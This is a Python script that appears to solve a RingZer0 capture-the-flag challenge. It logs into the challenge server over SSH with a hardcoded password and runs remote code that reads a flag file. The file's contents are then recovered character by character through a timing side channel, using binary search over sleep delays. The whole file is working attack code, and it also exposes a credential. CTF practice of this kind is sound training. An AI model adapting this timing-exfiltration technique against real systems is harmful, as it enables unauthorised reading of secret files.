#!/usr/bin/env python3
import os
import string
import time

import paramiko


HOST = "challenges.ringzer0ctf.com"
PORT = 10220
USER = "level3"
PASSWORD = "FLAG-a78i8TFD60z3825292rJ9JK12gIyVI5P"
ALPHABET = string.digits + string.ascii_uppercase + string.ascii_lowercase + "-_{}"
PREFIX = ""
TOTAL_LEN = 37
SLEEP_TRUE = 2.2
THRESHOLD = 1.25


def read_some(chan, timeout=0.4):
    end = time.time() + timeout
    chunks = []
    while time.time() < end:
        while chan.recv_ready():
            chunks.append(chan.recv(8192).decode("utf-8", "replace"))
            end = time.time() + 0.12
        time.sleep(0.025)
    return "".join(chunks)


def condition_timing(pos, candidates):
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(
        HOST,
        port=PORT,
        username=USER,
        password=PASSWORD,
        look_for_keys=False,
        allow_agent=False,
        timeout=20,
        auth_timeout=20,
        banner_timeout=20,
    )
    chan = client.invoke_shell(term="vt100", width=180, height=60)
    read_some(chan, 1.0)
    chan.send("python3\n")
    read_some(chan, 0.8)
    code = """
import time
f=open('/home/level3/flag.txt').read().strip()
time.sleep(%r if f[%d] in %r else 0)
raise SystemExit
""" % (SLEEP_TRUE, pos, candidates)
    t0 = time.monotonic()
    chan.send(code + "\n")
    seen = ""
    deadline = time.monotonic() + SLEEP_TRUE + 5
    while time.monotonic() < deadline:
        seen += read_some(chan, 0.2)
        if "Command executed" in seen:
            break
    elapsed = time.monotonic() - t0
    chan.close()
    client.close()
    return elapsed, elapsed >= THRESHOLD


def find_char(pos):
    chars = list(ALPHABET)
    trace = []
    while len(chars) > 1:
        mid = len(chars) // 2
        left = "".join(chars[:mid])
        elapsed, is_left = condition_timing(pos, left)
        trace.append((left, elapsed, is_left))
        chars = chars[:mid] if is_left else chars[mid:]
    return chars[0], trace


def main():
    nonce = os.environ.get("NONCE", "manual")
    flag = list(PREFIX + "?" * (TOTAL_LEN - len(PREFIX)))
    print("NONCE=%s" % nonce, flush=True)
    print("ALPHABET=%s TRUE_SLEEP=%.2f THRESHOLD=%.2f" % (ALPHABET, SLEEP_TRUE, THRESHOLD), flush=True)
    for pos in range(len(PREFIX), TOTAL_LEN):
        ch, trace = find_char(pos)
        flag[pos] = ch
        trace_s = ";".join("%s:%.2f:%s" % (group, elapsed, int(is_left)) for group, elapsed, is_left in trace)
        print("POS=%02d CH=%s FLAG_SO_FAR=%s TRACE=%s" % (pos, ch, "".join(flag), trace_s), flush=True)
    print("FINAL_FLAG=%s" % "".join(flag), flush=True)


if __name__ == "__main__":
    main()
